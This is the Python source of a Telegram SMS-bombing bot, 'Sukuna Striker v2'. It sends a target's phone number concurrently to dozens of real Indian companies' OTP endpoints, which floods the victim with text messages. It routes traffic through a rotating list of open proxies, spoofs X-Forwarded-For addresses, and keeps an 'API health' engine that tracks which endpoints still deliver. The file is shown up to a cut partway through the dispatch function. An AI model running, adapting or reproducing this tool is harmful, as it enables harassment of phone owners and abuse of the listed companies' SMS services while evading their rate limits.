# -*- coding: utf-8 -*-
# file: bettersms.py — Sukuna Striker v2
# python: 3.10+ | deps: telebot, requests
# run: python bettersms.py

import telebot
import requests
import time
import json
import os
import random
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from telebot import types
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ╔══════════════════════════════════════════════════════════════════╗
# ║   SUKUNA STRIKER v2 — concurrent engine + live API health        ║
# ╚══════════════════════════════════════════════════════════════════╝

BOT_TOKEN        ="your_bot_token"
bot              = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
BOT_USERNAME     = "@sms_flood_dc_bot"
OWNER_ID         = your_chat_id
DEFAULT_ADMIN    =  admin_chat_id
ADMIN_IDS        = [OWNER_ID, DEFAULT_ADMIN]

DEVELOPER_USERNAME = "@ryomen_sukuna_67"
FOOTER = (
    "\n<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
    "<b>⚡ Created by sukuna developer</b>\n"
    f"<b>📞 Support: {DEVELOPER_USERNAME}</b>"
)

def add_footer(text):
    if "Created by sukuna developer" in text:
        return text
    return text + FOOTER

# ─── ENGINE TUNING ────────────────────────────────────────────────
DISPATCH_WORKERS      = 16      # parallel HTTP workers per attack
API_TIMEOUT           = 8       # per-request seconds
HEALTH_INTERVAL       = 60      # seconds between health sweeps
HEALTH_BATCH          = 8       # APIs tested per sweep tick
HEALTH_FAIL_LIMIT     = 3       # consecutive fails → cooldown
HEALTH_COOLDOWN       = 300     # 5 min cold for dead API
RATE_LIMIT_COOLDOWN   = 120     # 2 min cold on 429
CANARY_PHONE          = "0000000000"   # health-check number (structurally invalid, no real SMS)
RETRY_PASS            = True    # retry transient failures once

STOP_EVENT = threading.Event()

# ─── MANDATORY CHANNELS ───────────────────────────────────────────
MUST_JOIN_CHANNELS = [
    {"name": "Telegram Channel", "url": "https://t.me/yt15t5t",
     "icon": "📢", "chat_id": None, "type": "telegram_public", "username": "yt15t5t"},
    {"name": "YouTube Academy",
     "url": "https://youtube.com/@sukuna_hacker-academy?si=SmvPyrn-SEYLricq",
     "icon": "🎬", "type": "external"},
]

# ─── CUSTOM EMOJI ─────────────────────────────────────────────────
EMOJI_SET_1 = [
    '<tg-emoji emoji-id="6289579292565178263">⚡</tg-emoji>',
    '<tg-emoji emoji-id="6053312054985498098">🔥</tg-emoji>',
    '<tg-emoji emoji-id="6055515910079257907">💥</tg-emoji>',
    '<tg-emoji emoji-id="6055339064800845752">🎯</tg-emoji>',
]
EMOJI_SET_2 = [
    '<tg-emoji emoji-id="5319160079465857105">🛡️</tg-emoji>',
    '<tg-emoji emoji-id="6239815031219820750">📡</tg-emoji>',
    '<tg-emoji emoji-id="6237774947524025498">🚀</tg-emoji>',
    '<tg-emoji emoji-id="6239829071467911642">📱</tg-emoji>',
    '<tg-emoji emoji-id="6147902731085420231">⚡</tg-emoji>',
    '<tg-emoji emoji-id="6147629438021408084">🔥</tg-emoji>',
    '<tg-emoji emoji-id="6235475653961979149">💣</tg-emoji>',
    '<tg-emoji emoji-id="6235445786759402354">🏆</tg-emoji>',
]
EMOJI_SET_3 = [
    '<tg-emoji emoji-id="5330237710655306682">📊</tg-emoji>',
    '<tg-emoji emoji-id="5334681713316479679">💰</tg-emoji>',
]

# ─── PROXY LIST ───────────────────────────────────────────────────
PROXY_LIST = [
    "1.0.136.129:8080", "1.0.170.50:8080", "1.1.109.141:9999",
    "1.1.189.58:8080", "1.1.220.100:8080", "1.10.141.115:8080",
    "1.10.146.76:3128", "1.117.83.95:80", "1.179.147.5:52210",
    "1.179.148.33:1080", "1.179.148.9:36476", "1.179.148.9:55636",
    "1.179.172.45:31225", "1.179.199.130:33333", "1.179.231.130:8080",
    "1.180.0.162:7302", "1.180.49.222:7302", "1.2.252.65:8080",
    "1.20.169.102:8080", "1.212.157.114:4145", "1.234.153.14:80",
    "1.4.198.167:8080", "1.52.198.150:16000", "1.52.198.221:16000",
    "1.54.172.229:16000", "1.9.167.35:60489", "100.1.53.24:5678",
    "100.27.183.62:8080", "101.108.112.243:8080", "101.108.113.83:8080",
    "101.109.107.206:8080", "101.109.119.24:8080", "101.109.217.20:8080",
    "101.109.245.200:4153", "101.109.76.109:4145", "101.128.107.36:1111",
    "101.128.93.144:8090", "101.2.161.118:8080", "101.200.241.24:3128",
    "101.251.204.174:8080", "101.255.106.94:8080", "101.255.107.118:8080",
    "101.255.119.206:8080", "101.255.119.26:8080", "101.255.137.49:80",
    "101.255.138.82:80", "101.255.148.2:8080", "101.255.150.238:1080",
    "101.255.158.78:1111", "101.255.166.134:1111", "101.255.208.18:8090",
    "101.255.208.62:8080", "101.255.210.1:1111", "101.255.210.1:11116",
    "101.255.211.42:1111", "101.255.211.54:8082", "101.255.32.42:8080",
    "101.255.53.105:8080", "101.255.69.26:8080", "101.32.34.4:8118",
    "101.47.16.15:7890", "101.51.121.29:4153", "101.51.138.138:8080",
    "101.91.242.198:6688", "102.0.0.118:80", "102.0.16.226:8080",
    "102.0.17.164:8080", "102.0.18.120:8080", "102.0.18.198:8080",
    "102.0.21.156:8080", "102.0.8.23:8080", "102.0.9.114:8080",
    "102.135.142.234:12354", "102.135.195.90:8082", "102.141.30.2:33333",
    "102.164.215.88:8080", "102.164.220.243:8080", "102.164.252.150:8080",
    "102.165.125.102:5678", "102.177.176.0:80", "102.177.176.100:80",
]

# ─── SMS APIs (unchanged) ─────────────────────────────────────────
INDIA_SMS_APIS = [
    {"name": "Lenskart", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phoneCode":"+91","telephone":"{p}"}}'},
    {"name": "NoBroker", "url": "https://www.nobroker.in/api/v3/account/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: f"phone={p}&countryCode=IN"},
    {"name": "PharmEasy", "url": "https://pharmeasy.in/api/v2/auth/send-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Wakefit", "url": "https://api.wakefit.co/api/consumer-sms-otp/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Byjus", "url": "https://api.byjus.com/v2/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Hungama", "url": "https://communication.api.hungama.com/v1/communication/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobileNo":"{p}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}'},
    {"name": "MeruCab", "url": "https://merucabapp.com/api/otp/generate",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: f"mobile_number={p}"},
    {"name": "Doubtnut", "url": "https://api.doubtnut.com/v4/student/login",
     "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"},
     "data": lambda p: f'{{"phone_number":"{p}","language":"en"}}'},
    {"name": "PenPencil", "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1",
     "method": "POST", "headers": {"content-type": "application/json; charset=utf-8"},
     "data": lambda p: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{p}"}}'},
    {"name": "Snitch", "url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile_number":"+91{p}"}}'},
    {"name": "DaycoIndia", "url": "https://ekyc.daycoindia.com/api/nscript_functions.php",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
     "data": lambda p: f"api=send_otp&brand=dayco&mob={p}&resend_otp=resend_otp"},
    {"name": "BeepKart", "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","city":362}}'},
    {"name": "LendingPlate", "url": "https://lendingplate.com/api.php",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
     "data": lambda p: f"mobiles={p}&resend=Resend"},
    {"name": "BikeFixup", "url": "https://api.bikefixup.com/api/v2/send-registration-otp",
     "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"},
     "data": lambda p: f'{{"phone":"{p}","app_signature":"4pFtQJwcz6y"}}'},
    {"name": "WellAcademy", "url": "https://wellacademy.in/store/api/numberLoginV2",
     "method": "POST", "headers": {"Content-Type": "application/json; charset=UTF-8"},
     "data": lambda p: f'{{"contact_no":"{p}"}}'},
    {"name": "ServeTel", "url": "https://api.servetel.in/v1/auth/otp",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=utf-8"},
     "data": lambda p: f"mobile_number={p}"},
    {"name": "GoPinkCabs", "url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
     "data": lambda p: f"check_mobile_number=1&contact={p}"},
    {"name": "Shemaroome", "url": "https://www.shemaroome.com/users/resend_otp",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
     "data": lambda p: f"mobile_no=%2B91{p}"},
    {"name": "Cossouq", "url": "https://www.cossouq.com/mobilelogin/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: f"mobilenumber={p}&otptype=register"},
    {"name": "MyImagineStore", "url": "https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
     "data": lambda p: f"mobile={p}"},
    {"name": "Otpless", "url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","selectedCountryCode":"+91"}}'},
    {"name": "MyHubble", "url": "https://api.myhubble.money/v1/auth/otp/generate",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phoneNumber":"{p}","channel":"SMS"}}'},
    {"name": "TataCapBiz", "url": "https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobileNumber":"{p}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}}'},
    {"name": "DealShare", "url": "https://services.dealshare.in/userservice/api/v1/user-login/send-login-code",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","hashCode":"k387IsBaTmn"}}'},
    {"name": "Snapmint", "url": "https://api.snapmint.com/v1/public/sign_up",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "HousingCom", "url": "https://login.housing.com/api/v2/send-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","country_url_name":"in"}}'},
    {"name": "RentoMojo", "url": "https://www.rentomojo.com/api/RMUsers/isNumberRegistered",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Khatabook", "url": "https://api.khatabook.com/v1/auth/request-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","app_signature":"wk+avHrHZf2"}}'},
    {"name": "Netmeds", "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Nykaa", "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: f"source=sms&app_version=3.0.9&mobile_number={p}&platform=ANDROID&domain=nykaa"},
    {"name": "RummyCircle", "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","isPlaycircle":false}}'},
    {"name": "Animall", "url": "https://animall.in/zap/auth/login",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","signupPlatform":"NATIVE_ANDROID"}}'},
    {"name": "PenPencilV3", "url": "https://xylem-api.penpencil.co/v1/users/register/64254d66be2a390018e6d348",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Entri", "url": "https://entri.app/api/v3/users/check-phone/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}"}}'},
    {"name": "Cosmofeed", "url": "https://prod.api.cosmofeed.com/api/user/authenticate",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","version":"1.4.28"}}'},
    {"name": "Aakash", "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile_number":"{p}","activity_type":"aakash-myadmission"}}'},
    {"name": "Revv", "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","deviceType":"website"}}'},
    {"name": "DeHaat", "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","client_id":"kisan-app"}}'},
    {"name": "A23Games", "url": "https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","device_id":"android123","model":"Google,Android SDK built for x86,10"}}'},
    {"name": "Spencers", "url": "https://jiffy.spencers.in/user/auth/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "PayMeIndia", "url": "https://api.paymeindia.in/api/v2/authentication/phone_no_verify/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","app_signature":"S10ePIIrbH3"}}'},
    {"name": "ShoppersStop", "url": "https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","type":"SIGNIN_WITH_MOBILE"}}'},
    {"name": "HyugaAuth", "url": "https://hyuga-auth-service.pratech.live/v1/auth/otp/generate",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "BigCash",
     "url": lambda p: f"https://www.bigcash.live/sendsms.php?mobile={p}&ip=192.168.1.1",
     "method": "GET", "headers": {"Referer": "https://www.bigcash.live/games/poker"}, "data": None},
    {"name": "LifestyleStores", "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"signInMobile":"{p}","channel":"sms"}}'},
    {"name": "WorkIndia",
     "url": lambda p: f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={p}&version_number=623",
     "method": "GET", "headers": {}, "data": None},
    {"name": "PokerBaazi", "url": "https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","mfa_channels":"phno"}}'},
    {"name": "My11Circle", "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp",
     "method": "POST", "headers": {"Content-Type": "application/json;charset=UTF-8"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "MamaEarth", "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "HomeTriangle", "url": "https://hometriangle.com/api/partner/xauth/signup/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "WellnessForever", "url": "https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer",
     "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"},
     "data": lambda p: 'method=firstRegisterApi&data={"customerMobile":"' + p + '","generateOtp":"true"}'},
    {"name": "HealthMug", "url": "https://api.healthmug.com/account/createotp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "Vyapar",
     "url": lambda p: f"https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={p}",
     "method": "GET", "headers": {}, "data": None},
    {"name": "Kredily", "url": "https://app.kredily.com/ws/v1/accounts/send-otp/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "TataMotors", "url": "https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","sendOtp":"true"}}'},
    {"name": "Moglix", "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","buildVersion":"24.0"}}'},
    {"name": "MyGov",
     "url": lambda p: f"https://auth.mygov.in/regapi/register_api_ver1/?&api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={p}&gender=male",
     "method": "GET", "headers": {}, "data": None},
    {"name": "TrulyMadly", "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","locale":"IN"}}'},
    {"name": "Apna", "url": "https://production.apna.co/api/userprofile/v1/otp/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","hash_type":"play_store"}}'},
    {"name": "CodFirm",
     "url": lambda p: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{p}&email=&storeUrl=bellavita1.myshopify.com",
     "method": "GET", "headers": {}, "data": None},
    {"name": "Swipe", "url": "https://app.getswipe.in/api/user/mobile_login",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","resend":true}}'},
    {"name": "MoreRetail", "url": "https://omni-api.moreretail.in/api/v1/login/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","hash_key":"XfsoCeXADQA"}}'},
    {"name": "CountryDelight", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","platform":"Android","mode":"new_user"}}'},
    {"name": "AstroSage",
     "url": lambda p: f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={p}",
     "method": "GET", "headers": {}, "data": None},
    {"name": "Rapido", "url": "https://customer.rapido.bike/api/otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "TooToo", "url": "https://tootoo.in/graphql",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: '{"query":"query sendOtp($mobile_no: String!, $resend: Int!) { sendOtp(mobile_no: $mobile_no, resend: $resend) { success __typename } }","variables":{"mobile_no":"' + p + '","resend":0}}'},
    {"name": "ConfirmTkt",
     "url": lambda p: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={p}",
     "method": "GET", "headers": {}, "data": None},
    {"name": "BetterHalf", "url": "https://api.betterhalf.ai/v2/auth/otp/send/",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","isd_code":"91"}}'},
    {"name": "Charzer", "url": "https://api.charzer.com/auth-service/send-otp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}","appSource":"CHARZER_APP"}}'},
    {"name": "NuvamaWealth", "url": "https://nma.nuvamawealth.com/edelmw-content/content/otp/register",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobileNo":"{p}","emailID":"test@example.com"}}'},
    {"name": "Mpokket", "url": "https://web-api.mpokket.in/registration/sendOtp",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile":"{p}"}}'},
    {"name": "ShipRocket", "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobileNumber":"{p}"}}'},
    {"name": "GoKwik", "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","country":"in"}}'},
    {"name": "NewMe", "url": "https://prodapi.newme.asia/web/otp/request",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"mobile_number":"{p}","resend_otp_request":true}}'},
    {"name": "Univest",
     "url": lambda p: f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={p}",
     "method": "GET", "headers": {}, "data": None},
    {"name": "Smytten", "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: f'{{"phone":"{p}","email":"test@example.com"}}'},
    {"name": "CaratLane", "url": "https://www.caratlane.com/cg/dhevudu",
     "method": "POST", "headers": {"Content-Type": "application/json"},
     "data": lambda p: '{"query":"mutation {SendOtp(input: {mobile: \\"' + p + '\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}) {status {message code}}}}"}'},
]

# ══════════════════════════════════════════════════════════════════
# HEALTH ENGINE
# ══════════════════════════════════════════════════════════════════

class APIHealth:
    __slots__ = ("name", "success", "fail", "consec_fail",
                 "latency_ms", "last_ok", "last_checked",
                 "disabled_until", "lock")
    def __init__(self, name):
        self.name = name
        self.success = 0
        self.fail = 0
        self.consec_fail = 0
        self.latency_ms = 0
        self.last_ok = 0
        self.last_checked = 0
        self.disabled_until = 0
        self.lock = threading.Lock()

API_STATS = {api["name"]: APIHealth(api["name"]) for api in INDIA_SMS_APIS}

def health_score(st):
    total = st.success + st.fail
    if total == 0:
        return 0.5  # unknown, mid-prior
    return st.success / total

def api_status(st):
    now = time.time()
    if now < st.disabled_until:
        return "disabled"
    if st.consec_fail >= HEALTH_FAIL_LIMIT:
        return "dead"
    if st.success == 0 and st.fail == 0:
        return "untested"
    if st.fail == 0:
        return "healthy"
    return "healthy" if health_score(st) >= 0.5 else "degraded"

def record_result(res, for_health=False):
    st = API_STATS[res.name]
    with st.lock:
        st.last_checked = time.time()
        if res.ok:
            st.success += 1
            st.consec_fail = 0
            st.last_ok = time.time()
            st.latency_ms = res.latency_ms
        else:
            st.fail += 1
            st.consec_fail += 1
            if res.reason == "rate_limited":
                st.disabled_until = max(st.disabled_until, time.time() + RATE_LIMIT_COOLDOWN)
            elif st.consec_fail >= HEALTH_FAIL_LIMIT:
                st.disabled_until = max(st.disabled_until, time.time() + HEALTH_COOLDOWN)

def get_working_apis():
    """Return APIs currently in good standing."""
    now = time.time()
    out = []
    for api in INDIA_SMS_APIS:
        st = API_STATS[api["name"]]
        if now < st.disabled_until:
            continue
        if st.consec_fail >= HEALTH_FAIL_LIMIT:
            continue
        out.append(api)
    return out

def health_report_text():
    counts = {"healthy": 0, "degraded": 0, "dead": 0, "disabled": 0, "untested": 0}
    last = 0
    for st in API_STATS.values():
        counts[api_status(st)] += 1
        last = max(last, st.last_checked)
    total = len(API_STATS)
    working = counts["healthy"] + counts["degraded"]
    when = datetime.fromtimestamp(last).strftime("%H:%M:%S") if last else "never"
    return (
        f"📊 <b>API HEALTH ENGINE</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"📡 Registered: <code>{total}</code>\n"
        f"🟢 Working:    <code>{working}</code>  (healthy {counts['healthy']} / degraded {counts['degraded']})\n"
        f"⚪ Untested:   <code>{counts['untested']}</code>\n"
        f"🟡 Disabled:   <code>{counts['disabled']}</code>\n"
        f"🔴 Dead:       <code>{counts['dead']}</code>\n"
        f"🕒 Last sweep: <code>{when}</code>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>"
    )

# ══════════════════════════════════════════════════════════════════
# HTTP LAYER
# ══════════════════════════════════════════════════════════════════

_thread_local = threading.local()

def get_session():
    s = getattr(_thread_local, "session", None)
    if s is None:
        s = requests.Session()
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=8, pool_maxsize=16, max_retries=0
        )
        s.mount("http://", adapter)
        s.mount("https://", adapter)
        _thread_local.session = s
    return s

class ProxyPool:
    def __init__(self, raw_list, cooldown=120):
        self.raw = list(raw_list)
        self.cooldown = cooldown
        self.dead_until = {}
        self.idx = 0
        self.lock = threading.Lock()

    def get(self):
        if not self.raw:
            return None
        with self.lock:
            now = time.time()
            for _ in range(len(self.raw)):
                p = self.raw[self.idx % len(self.raw)]
                self.idx += 1
                if self.dead_until.get(p, 0) <= now:
                    return p
            return None

    def to_dict(self, raw):
        if not raw:
            return None
        return {"http": f"http://{raw}", "https": f"http://{raw}"}

    def mark_dead(self, raw):
        if not raw:
            return
        with self.lock:
            self.dead_until[raw] = time.time() + self.cooldown

    def revive_all(self):
        with self.lock:
            self.dead_until.clear()

PROXY_POOL = ProxyPool(PROXY_LIST, cooldown=120)

class APIResult:
    __slots__ = ("name", "ok", "status", "latency_ms", "reason")
    def __init__(self, name, ok, status, latency_ms, reason=""):
        self.name = name
        self.ok = ok
        self.status = status
        self.latency_ms = latency_ms
        self.reason = reason

def _build_headers(api, phone):
    h = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36",
        "Accept": "application/json, text/plain, */*",
        "X-Forwarded-For": f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
    }
    if api.get("headers"):
        h.update(api["headers"])
    return h

def _classify_flood(r):
    """Did this look like an OTP was dispatched?"""
    if r.status_code in (200, 201, 202):
        body = (r.text or "")[:400].lower()
        for bad in ("invalid", "error", "failed", "not found", "blocked", "too many", "not exist"):
            if bad in body:
                return False, f"body:{bad}"
        return True, "ok"
    if r.status_code == 429:
        return False, "rate_limited"
    if 500 <= r.status_code < 600:
        return False, f"http:{r.status_code}"
    return False, f"http:{r.status_code}"

def _classify_health(r):
    """Reachability check — any HTTP response = API is alive."""
    if r.status_code in (200, 201, 202, 400, 401, 403, 404, 405, 422):
        return True, f"http:{r.status_code}"
    if r.status_code == 429:
        return True, "rate_limited_alive"
    if 500 <= r.status_code < 600:
        return False, f"http:{r.status_code}"
    return False, f"http:{r.status_code}"

def call_api(api, phone, timeout=API_TIMEOUT, health_mode=False):
    name = api["name"]
    headers = _build_headers(api, phone)
    try:
        url = api["url"](phone) if callable(api["url"]) else api["url"]
    except Exception as e:
        return APIResult(name, False, 0, 0, f"urlfn:{e}")
    try:
        body = api["data"](phone) if callable(api.get("data")) else api.get("data", "")
    except Exception as e:
        return APIResult(name, False, 0, 0, f"datafn:{e}")

    proxies = PROXY_POOL.to_dict(PROXY_POOL.get())
    session = get_session()

    def _send(prox):
        t0 = time.perf_counter()
        if api["method"] == "POST":
            r = session.post(url, data=body, headers=headers,
                             proxies=prox, timeout=timeout, verify=False)
        else:
            r = session.get(url, headers=headers,
                            proxies=prox, timeout=timeout, verify=False)
        return r, (time.perf_counter() - t0) * 1000

    # attempt with proxy, fall back to direct on proxy failure
    if proxies:
        try:
            r, dt = _send(proxies)
            ok, reason = (_classify_health(r) if health_mode else _classify_flood(r))
            return APIResult(name, ok, r.status_code, dt, reason)
        except requests.exceptions.ProxyError:
            PROXY_POOL.mark_dead(proxies["http"].split("://", 1)[1])
        except requests.exceptions.ConnectTimeout:
            PROXY_POOL.mark_dead(proxies["http"].split("://", 1)[1])
        except Exception:
            pass

    try:
        r, dt = _send(None)
        ok, reason = (_classify_health(r) if health_mode else _classify_flood(r))
        return APIResult(name, ok, r.status_code, dt, reason)
    except requests.exceptions.Timeout:
        return APIResult(name, False, 0, timeout * 1000, "timeout")
    except requests.exceptions.ConnectionError:
        return APIResult(name, False, 0, 0, "conn")
    except Exception as e:
        return APIResult(name, False, 0, 0, str(e)[:40])

def dispatch_attack(apis, phone, workers=DISPATCH_WORKERS, progress_cb=None):
    """Fire all APIs concurrently. Returns (results, ok_count, bad_count)."""
    results, ok, bad = [], 0, 0
    if not apis:
        return results, 0, 0
    total = len(apis)
    with ThreadPoolExecutor(max_workers=workers) as pool:
        future_map = {pool.submit(call_api, api, phone): api for api in apis}
        for i, fut in enumerate(as_completed(future_map)):
            api = future_map[fut]
            try:
                res = fut.result(timeout=API_TIMEOUT + 5)
            except Exception as e:
                res = APIResult(api["name"], False, 0, 0, f"future:{e}")
            results.append(res)
            record_result(res)
            if res.ok:
                ok += 1
            else:
                bad += 1
